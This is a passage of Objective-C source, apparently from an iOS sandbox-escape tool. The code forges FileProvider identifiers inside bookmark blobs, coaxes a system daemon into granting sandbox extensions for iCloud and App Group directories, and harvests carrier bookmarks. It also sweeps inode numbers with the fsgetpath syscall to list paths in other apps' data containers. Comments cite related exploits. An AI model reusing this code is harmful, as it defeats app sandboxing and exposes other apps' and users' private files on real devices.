        if (outErr)
            *outErr = kvcError.length ? kvcError
                    : (resolveError ? [NSString stringWithFormat:@"%@ %ld %@",
                                        resolveError.domain, (long)resolveError.code,
                                        resolveError.localizedDescription ?: @""]
                                    : @"empty scope token");
    }
    if (outURL) *outURL = resolved;
    if (outScope) *outScope = scope;
    return scope.length > 0;
}

#pragma mark - bookmark blob structure

static uint32_t BMRead32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

#pragma mark - bookmark record lookup

/// Record offset for a TOC key, or UINT32_MAX. Walks the whole TOC chain.
static uint32_t BMKeyOffset(NSData *bm, NSUInteger hdr, uint32_t key) {
    BOOL ok = YES;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next  = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(bm, e, &ok);
            uint32_t o = BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

#pragma mark - bookmark serializer

/// Re-serializes a bookmark, preserving its header and TOC chain. Array records (0x0601)
/// hold child offsets, so children are emitted first and the offsets rewritten.
static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad);

/// Appends one record and returns its new offset (relative to hdr).
static uint32_t BMAppend(NSMutableData *body, uint32_t type, const void *data, uint32_t len) {
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len), t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

static uint32_t BMEmit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                       NSMutableData *body, NSMutableDictionary *memo,
                       uint32_t leafOldOff, NSData *leafReplacement,
                       uint32_t leafType, BOOL *bad) {
    if (*bad) return 0;
    // The leaf is emitted fresh, at its new length, and must not be memoised
    // against the old offset in case the same string record is shared.
    if (oldOff == leafOldOff && leafReplacement) {
        return BMAppend(body, leafType, leafReplacement.bytes, (uint32_t)leafReplacement.length);
    }
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len  = BMRead32(src, base, &ok);
    uint32_t type = BMRead32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = BMRead32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(BMEmit(src, hdr, c, body, memo, leafOldOff, leafReplacement,
                                        leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = BMAppend(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = BMAppend(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

#pragma mark - the FileProvider item identifier (bookmark key 0x2070)

/// Raw bytes of the record a TOC key points at, with its type. Nil when the key is absent.
static NSData *BMRecordFor(NSData *bm, uint32_t key, uint32_t *outType) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok) return nil;
    uint32_t off = BMKeyOffset(bm, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len  = BMRead32(bm, base, &ok);
    uint32_t type = BMRead32(bm, base + 4, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    if (outType) *outType = type;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

/// Full rebuild replacing ONE TOC key's record wholesale (any length/type), or dropping it.

static NSData *RebuildWithKey(NSData *src, uint32_t key, NSData *newRec,
                              uint32_t newType, BOOL drop, NSString **err) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) { if (err) *err = @"bad header"; return nil; }
    uint32_t targetOff = BMKeyOffset(src, hdr, key);
    if (targetOff == UINT32_MAX && drop) {
        if (err) *err = [NSString stringWithFormat:@"key 0x%04x absent", key];
        return nil;
    }

    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = BMRead32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = BMRead32(src, t + 8, &ok), next = BMRead32(src, t + 12, &ok);
        uint32_t count = BMRead32(src, t + 16, &ok);
        if (!ok || count > 256) { if (err) *err = @"bad TOC"; return nil; }
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(src, e, &ok), o = BMRead32(src, e + 4, &ok);
            if (!ok) { if (err) *err = @"bad TOC entry"; return nil; }
            if (drop && k == key) continue;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) { if (err) *err = @"no TOC"; return nil; }
    if (targetOff == UINT32_MAX && newRec) {
        NSMutableArray *primary = tocEntries[0];
        if (primary.count >= 256) { if (err) *err = @"primary TOC full"; return nil; }
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t k = [kv[0] unsignedIntValue], o = [kv[1] unsignedIntValue];
            uint32_t n = BMEmit(src, hdr, o, body, memo,
                                newRec ? targetOff : UINT32_MAX, newRec, newType, &bad);
            if (bad) { if (err) *err = @"record walk failed"; return nil; }
            [ne addObject:@[@(k), @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4)
                        withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *outBM = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [outBM appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)outBM.length);
    [outBM replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return outBM;
}

/// Minimal in-place forge: append the new record and repoint every TOC entry for
/// `key` at it. RebuildWithKey re-serializes the whole body; this variant moves no
/// existing byte, so a layout an OS parses strictly (0x1004/0x1005 arrays and all)
/// stays exactly as the OS wrote it.
static NSData *PatchKey(NSData *src, uint32_t key, NSData *rec,
                        uint32_t newType, NSString **err) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) { if (err) *err = @"bad header"; return nil; }
    if (BMKeyOffset(src, hdr, key) == UINT32_MAX) {
        if (err) *err = [NSString stringWithFormat:@"key 0x%04x absent", key];
        return nil;
    }
    if (!rec) { if (err) *err = @"no record"; return nil; }

    NSMutableData *out = [src mutableCopy];
    while (out.length % 4) { uint8_t z = 0; [out appendBytes:&z length:1]; }
    uint32_t newOff = (uint32_t)(out.length - hdr);
    uint32_t len = OSSwapHostToLittleInt32((uint32_t)rec.length);
    uint32_t type = OSSwapHostToLittleInt32(newType);
    [out appendBytes:&len length:4];
    [out appendBytes:&type length:4];
    [out appendData:rec];
    while (out.length % 4) { uint8_t z = 0; [out appendBytes:&z length:1]; }

    // Every key 0x2070 entry in every TOC table, not just the first one the lookup
    // stops at. Duplicate copies must agree or the daemon may read the stale one.
    uint32_t tocOff = BMRead32(src, hdr, &ok);
    int guard = 0, patched = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next  = BMRead32(src, t + 12, &ok);
        uint32_t count = BMRead32(src, t + 16, &ok);
        if (!ok || count > 256) { if (err) *err = @"bad TOC"; return nil; }
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(src, e, &ok);
            if (!ok) { if (err) *err = @"bad TOC entry"; return nil; }
            if (k == key) {
                uint32_t v = OSSwapHostToLittleInt32(newOff);
                [out replaceBytesInRange:NSMakeRange(e + 4, 4) withBytes:&v length:4];
                patched++;
            }
        }
        tocOff = next;
    }
    if (!patched) { if (err) *err = @"no TOC entry for key"; return nil; }
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)out.length);
    [out replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return out;
}

#pragma mark - record graph (TOC keys and array children)

/// Record payload at any offset, TOC key or array child. Offsets are relative to the
/// bookmark header, exactly as the TOC stores them.
static NSData *BMRecordAt(NSData *bm, uint32_t off, uint32_t *outType, BOOL *outOK) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (outOK) *outOK = NO;
    if (!ok || off == UINT32_MAX || hdr + off + 8 > bm.length) return nil;
    NSUInteger base = hdr + off;
    uint32_t len  = BMRead32(bm, base, &ok);
    uint32_t type = BMRead32(bm, base + 4, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    if (outType) *outType = type;
    if (outOK) *outOK = YES;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

/// Child offsets of an array record (type 0x0601). A slim bookmark keeps the path
/// components here, one string record per component, and no TOC key reaches them.
static NSArray<NSNumber *> *BMChildren(NSData *bm, uint32_t off) {
    uint32_t type = 0;
    BOOL ok = NO;
    NSData *rec = BMRecordAt(bm, off, &type, &ok);
    if (!ok || type != 0x0601) return @[];
    NSMutableArray *kids = [NSMutableArray array];
    for (NSUInteger i = 0; i + 4 <= rec.length; i += 4) {
        uint32_t v = 0;
        [rec getBytes:&v range:NSMakeRange(i, 4)];
        [kids addObject:@(OSSwapLittleToHostInt32(v))];
    }
    return kids;
}

/// Every TOC entry with the table it came from; duplicate keys across tables are kept.
static NSArray<NSDictionary *> *BMTOCEntries(NSData *bm) {
    NSMutableArray *out = [NSMutableArray array];
    BOOL ok = YES;
    uint32_t hdr = BMRead32(bm, 12, &ok);
    if (!ok) return out;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0, table = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next  = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(bm, e, &ok), o = BMRead32(bm, e + 4, &ok);
            if (!ok) break;
            [out addObject:@{ @"key": @(k), @"off": @(o), @"table": @(table) }];
        }
        tocOff = next;
        table++;
    }
    return out;
}

/// BMEmit, but the replacement set is every leaf offset in `repl` with its own type.
static uint32_t BMEmitMulti(NSData *src, NSUInteger hdr, uint32_t oldOff,
                            NSMutableData *body, NSMutableDictionary *memo,
                            NSDictionary *repl, NSDictionary *types, BOOL *bad) {
    if (*bad) return 0;
    NSData *leaf = repl[@(oldOff)];
    if (leaf) {
        uint32_t t = [types[@(oldOff)] unsignedIntValue];
        return BMAppend(body, t, leaf.bytes, (uint32_t)leaf.length);
    }
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len  = BMRead32(src, base, &ok);
    uint32_t type = BMRead32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = BMRead32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(BMEmitMulti(src, hdr, c, body, memo, repl, types, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = BMAppend(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = BMAppend(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

/// Rebuild with several leaves replaced at once, keyed by their old offsets. One pass is
/// required because each rebuild renumbers every offset.
static NSData *RebuildLeaves(NSData *src, NSDictionary *repl, NSDictionary *types,
                             NSString **err) {
    BOOL ok = YES;
    uint32_t hdr = BMRead32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) { if (err) *err = @"bad header"; return nil; }

    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = BMRead32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = BMRead32(src, t + 8, &ok), next = BMRead32(src, t + 12, &ok);
        uint32_t count = BMRead32(src, t + 16, &ok);
        if (!ok || count > 256) { if (err) *err = @"bad TOC"; return nil; }
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = BMRead32(src, e, &ok), o = BMRead32(src, e + 4, &ok);
            if (!ok) { if (err) *err = @"bad TOC entry"; return nil; }
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) { if (err) *err = @"no TOC"; return nil; }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t k = [kv[0] unsignedIntValue], o = [kv[1] unsignedIntValue];
            uint32_t n = BMEmitMulti(src, hdr, o, body, memo, repl, types, &bad);
            if (bad) { if (err) *err = @"record walk failed"; return nil; }
            [ne addObject:@[@(k), @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe, tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4)
                        withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *outBM = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [outBM appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)outBM.length);
    [outBM replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return outBM;
}

/// Resolve and report which URL came back - the whole point of the swap tests is WHICH
/// path the daemon hands back, not merely whether it succeeded.


/// Swap one `fp:` identifier's item component, keeping everything else - including the
/// 32-byte base64 prefix - byte for byte.


static NSString *FPIDMake(NSString *blob, NSString *provider, NSString *domain, NSString *item) {
    return [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, provider, domain, item];
}

#pragma mark - fsgetpath

#include <sys/syscall.h>
#include <sys/mount.h>
#include <sys/attr.h>

#ifndef SYS_fsgetpath
#define SYS_fsgetpath 557
#endif

/// fsgetpath(buf, buflen, fsid*, objid) -> length, or -1/errno.
static long FsGetPath(char *buf, size_t len, fsid_t fsid, uint64_t objid) {
    return syscall(SYS_fsgetpath, buf, len, &fsid, objid);
}

/// The object ID the filesystem reports for a path. A bookmark's 0x2012 may use this
/// number while st_ino uses a different, sandbox-visible one; both are reported so a
/// forge can tell which namespace it has to write.
static NSDictionary *HDProbeFileID(NSString *path) {
    NSMutableDictionary *out = [NSMutableDictionary dictionary];
    struct stat st = {0};
    if (lstat(path.fileSystemRepresentation, &st) == 0)
        out[@"st_ino"] = @((uint64_t)st.st_ino);
    else
        out[@"st_ino_errno"] = @(errno);

    struct attrlist al = {0};
    al.bitmapcount = ATTR_BIT_MAP_COUNT;
    al.commonattr = ATTR_CMN_RETURNED_ATTRS | ATTR_CMN_FILEID;
    struct __attribute__((aligned(4), packed)) {
        uint32_t length;
        attribute_set_t returned;
        uint64_t fileID;
    } buf = {0};
    if (getattrlist(path.fileSystemRepresentation, &al, &buf, sizeof(buf), 0) == 0) {
        out[@"file_id"] = @(buf.fileID);
        out[@"returned"] = @(buf.returned.commonattr);
    } else {
        out[@"file_id_errno"] = @(errno);
    }
    return out;
}

/// Name an object ID through fsgetpath on the mobile volume, or say which errno it hit.
static NSString *HDObjectPath(uint64_t objid) {
    struct statfs sfs;
    if (statfs("/private/var/mobile", &sfs) != 0)
        return [NSString stringWithFormat:@"statfs errno %d", errno];
    char buf[PATH_MAX] = {0};
    if (FsGetPath(buf, sizeof(buf), sfs.f_fsid, objid) < 0)
        return [NSString stringWithFormat:@"errno %d", errno];
    NSString *p = [NSString stringWithUTF8String:buf];
    return p.length ? p : @"";
}

#pragma mark - inode sweep as a capability

NSDictionary *hd_inode_sweep(unsigned long long maxInodes, double seconds) {
    struct statfs sfs;
    if (statfs("/private/var/mobile", &sfs) != 0)
        return @{ @"tried": @0, @"resolved": @0, @"hidden": @0, @"elapsed": @0,
                  @"categories": @[], @"paths": @[] };
    fsid_t fsid = sfs.f_fsid;
    NSString *ourContainer = [[[NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES) firstObject]
        stringByDeletingLastPathComponent] copy];

    NSMutableArray<NSDictionary *> *paths = [NSMutableArray array];
    NSDate *t0 = [NSDate date];
    unsigned long long tried = 0, resolved = 0, hidden = 0;
    char buf[PATH_MAX];

    // name -> @[total, hidden, NSMutableArray samples]
    NSMutableDictionary *cats = [NSMutableDictionary dictionary];
    void (^bump)(NSString *, BOOL, NSString *) = ^(NSString *cat, BOOL isHidden, NSString *p) {
        NSMutableArray *c = cats[cat];
        if (!c) { c = [NSMutableArray arrayWithObjects:@0, @0, [NSMutableArray array], nil]; cats[cat] = c; }
        c[0] = @([c[0] unsignedLongLongValue] + 1);
        if (isHidden) {
            c[1] = @([c[1] unsignedLongLongValue] + 1);
            NSMutableArray *samples = c[2];
            if (samples.count < 8) [samples addObject:p];
        }
    };

    for (unsigned long long ino = 1; ino <= maxInodes; ino++) {
        if (-[t0 timeIntervalSinceNow] > seconds) break;
        tried++;
        if (FsGetPath(buf, sizeof(buf), fsid, ino) < 0) continue;
        resolved++;
        NSString *p = @(buf);
        if (!p) continue;
        struct stat st;
        BOOL accessible = (lstat(p.fileSystemRepresentation, &st) == 0);
        if (!accessible) hidden++;

        NSString *cat;
        if (ourContainer.length && [p hasPrefix:ourContainer]) {
            cat = @"our own container";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Data/Application/"]) {
            cat = @"other apps' data containers";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Shared/AppGroup/"]) {
            cat = @"app groups";
        } else if ([p hasPrefix:@"/private/var/mobile/Containers/Data/PluginKitPlugin/"]) {
            cat = @"app extensions";
        } else if ([p hasPrefix:@"/private/var/mobile/Library/"]) {
            cat = @"user Library";
        } else if ([p hasPrefix:@"/private/var/mobile/Media/"]) {
            cat = @"user Media";
        } else {
            cat = @"other";
        }
        bump(cat, !accessible, p);

        [paths addObject:@{ @"ino": @(ino), @"path": p, @"accessible": @(accessible) }];
    }

    NSMutableArray *catsOut = [NSMutableArray array];
    for (NSString *k in [cats.allKeys sortedArrayUsingComparator:^NSComparisonResult(NSString *a, NSString *b) {
        return [cats[b][0] compare:cats[a][0]];
    }]) {
        NSArray *c = cats[k];
        [catsOut addObject:@{ @"name": k, @"total": c[0], @"hidden": c[1], @"samples": c[2] }];
    }

    double el = -[t0 timeIntervalSinceNow];
    L(@"inode sweep: %llu tried, %llu resolved, %llu hidden, %.2fs", tried, resolved, hidden, el);
    for (NSDictionary *c in catsOut)
        L(@"   %-32s total %@  hidden %@", [c[@"name"] UTF8String], c[@"total"], c[@"hidden"]);

    NSArray<NSDictionary *> *completed = [paths copy];
    return @{ @"tried": @(tried), @"resolved": @(resolved), @"hidden": @(hidden),
              @"elapsed": @(el), @"categories": catsOut, @"paths": completed };
}

/// A carrier bookmark plus the two identifier components we must reuse verbatim: the
/// prefix (ignored by the daemon but structurally required) and a REAL domain UUID.
///
/// Success is cached forever; failure is not. The first attempt can lose a race with
/// daemon startup, and caching that failure used to poison every later grant until the
/// app was relaunched. A failed attempt is retried at most once every 3s.
static NSData *gCarrierBM = nil;
static NSString *gCarrierBlob = nil, *gCarrierDomain = nil, *gCarrierSource = nil;
static NSString *gCarrierError = nil;
static NSTimeInterval gCarrierFailedAt = 0;

static NSLock *CarrierLock(void) {
    static NSLock *l;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ l = [NSLock new]; });
    return l;
}

/// `<blob>` out of `fp:/<blob>/<provider>/<domain>/<item>`. M7C10 splits at the first
/// `/com.` so a blob that itself contains slashes stays intact, then falls back to the
/// plain second component (blobswap reads parts[1]).
static BOOL ParseFPBlob(NSString *fpid, NSString **outBlob) {
    if (![fpid hasPrefix:@"fp:/"]) return NO;
    NSRange provRange = [fpid rangeOfString:@"/com." options:0
                                    range:NSMakeRange(4, fpid.length - 4)];
    if (provRange.location != NSNotFound && provRange.location > 4) {
        NSString *blob = [fpid substringWithRange:NSMakeRange(4, provRange.location - 4)];
        if (blob.length) { if (outBlob) *outBlob = blob; return YES; }
    }
    NSArray<NSString *> *parts = [fpid componentsSeparatedByString:@"/"];
    if (parts.count >= 4 && [parts[1] length]) {
        if (outBlob) *outBlob = parts[1];
        return YES;
    }
    return NO;
}

/// Bookmark `path`, read TOC key 0x2070, and if it names an fp item hand back both the
/// bookmark and the blob.
static BOOL ExtractCarrier(NSString *path, NSData **outBM, NSString **outBlob,
                           NSString **outErr) {
    NSString *bmErr = nil;
    NSData *bm = BookmarkFor(path, &bmErr);
    if (!bm.length) {
        if (outErr) *outErr = bmErr ?: @"bookmark failed";
        return NO;
    }
    NSData *rec = BMRecordFor(bm, 0x2070, NULL);
    NSString *fpid = rec.length
        ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
    if (!ParseFPBlob(fpid, outBlob)) {
        if (outErr) *outErr = fpid.length
            ? [@"no fp blob in " stringByAppendingString:fpid] : @"no 0x2070 record";
        return NO;
    }
    if (outBM) *outBM = bm;
    return YES;
}

/// Carrier hunting inside one directory, depth-capped and 16 entries per level, exactly
/// like M7C10's scan_carrier_dir.
static BOOL ScanCarrierDir(NSString *dir, NSUInteger maxDepth,
                           NSData **outBM, NSString **outBlob) {
    if (ExtractCarrier(dir, outBM, outBlob, NULL)) return YES;
    if (maxDepth == 0) return NO;
    NSArray<NSString *> *entries =
        [NSFileManager.defaultManager contentsOfDirectoryAtPath:dir error:nil];
    NSUInteger checked = 0;
    for (NSString *entry in entries) {
        if ([entry hasPrefix:@"."]) continue;
        NSString *child = [dir stringByAppendingPathComponent:entry];
        if (ExtractCarrier(child, outBM, outBlob, NULL)) return YES;
        if (maxDepth > 1 && ScanCarrierDir(child, maxDepth - 1, outBM, outBlob)) return YES;
        if (++checked >= 16) break;
    }
    return NO;
}

/// Resolve `path`'s own bookmark and consume the returned extension. The daemon then
/// extends its own file access to that directory, which is what makes the next bookmark
/// (CloudDocs, or an App Group) readable from inside our sandbox. blobswap bootstraps
/// the exact same way with the Mobile Documents parent.
static void BootstrapScope(NSString *path) {
    NSData *bm = BookmarkFor(path, NULL);
    if (!bm.length) return;
    NSData *scope = nil;
    NSString *err = nil;
    // Mobile Documents is resolved by the daemon through FileProvider/CloudDocs
    // coordination, which can take well over 4 s on a device with iCloud Drive off;
    // everything else answers immediately (EPERM or a token).
    NSTimeInterval timeout = [path hasSuffix:@"/Library/Mobile Documents"] ? 10.0 : 4.0;
    if (HDResolveBookmark(bm, NULL, &scope, timeout, &err)) ConsumeScope(scope);
    else L(@"carrier bootstrap %@: %@", path.lastPathComponent, err ?: @"failed");
}

/// M7C10's multi-source carrier: Mobile Documents → com~apple~CloudDocs → a Mobile
/// Documents child → an App Group's File Provider Storage. Bootstrap first so the
/// bookmarks we need become readable, then harvest the 0x2070 fp identifier.
static BOOL FPCarrier(NSData **outBM, NSString **outBlob, NSString **outDomain,
                      NSString **outErr) {
    if (!gConn || gConnDead) hd_connect();
    NSLock *lock = CarrierLock();
    [lock lock];
    if (gCarrierBM && gCarrierBlob.length) {
        NSData *bm = gCarrierBM;
        NSString *blob = gCarrierBlob, *dom = gCarrierDomain;
        [lock unlock];
        if (outBM) *outBM = bm;
        if (outBlob) *outBlob = blob;
        if (outDomain) *outDomain = dom;
        if (outErr) *outErr = nil;
        return YES;
    }
    NSTimeInterval now = [NSDate timeIntervalSinceReferenceDate];
    if (gCarrierFailedAt && now - gCarrierFailedAt < 3.0) {
        NSString *err = gCarrierError;
        [lock unlock];
        if (outErr) *outErr = err ?: @"carrier unavailable";
        return NO;
    }
    [lock unlock];

    NSString *docs = @"/private/var/mobile/Library/Mobile Documents";
    NSData *bm = nil;
    NSString *blob = nil, *source = nil, *reason = nil;
    NSString *docsBMErr = nil, *cloudErr = nil, *ownErr = nil;

    // 1. Mobile Documents itself, bootstrapped through the daemon first.
    NSData *docsBM = BookmarkFor(docs, &docsBMErr);
    if (docsBM.length) {
        NSData *rec = BMRecordFor(docsBM, 0x2070, NULL);
        NSString *fpid = rec.length
            ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
        if (ParseFPBlob(fpid, &blob)) { bm = docsBM; source = @"Mobile Documents"; }
        BootstrapScope(docs);
    }

    // 2. com~apple~CloudDocs, then a shallow scan of Mobile Documents.
    if (!bm) {
        NSString *cloud = [docs stringByAppendingPathComponent:@"com~apple~CloudDocs"];
        if (ExtractCarrier(cloud, &bm, &blob, &cloudErr)) source = @"com~apple~CloudDocs";
        else if (ScanCarrierDir(docs, 2, &bm, &blob)) source = @"Mobile Documents child";
    }

